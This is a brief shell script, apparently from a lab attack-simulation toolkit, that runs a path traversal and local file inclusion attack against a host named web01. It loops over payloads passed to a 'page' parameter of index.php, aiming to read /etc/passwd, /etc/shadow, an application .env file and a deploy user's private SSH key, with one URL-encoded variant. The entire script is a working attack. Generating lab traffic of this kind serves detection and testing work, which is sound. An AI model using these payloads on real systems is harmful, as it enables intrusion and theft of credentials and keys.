#!/bin/sh
# Path traversal / local file inclusion against web01: read files outside the web root (T1190).
STEP_TOTAL=1; . /lab/attacks/lib.sh
use_ip
step "Reading server files through web01"
for f in ../../../../etc/passwd ../../../../etc/shadow ../../../../etc/hosts \
         ../../../../var/www/.env ../../../../home/deploy/.ssh/id_rsa ..%2f..%2f..%2fetc%2fpasswd; do
    hit "/index.php?page=$f"; nap
done
say "path traversal payloads sent"
done_attack "traversal finished"
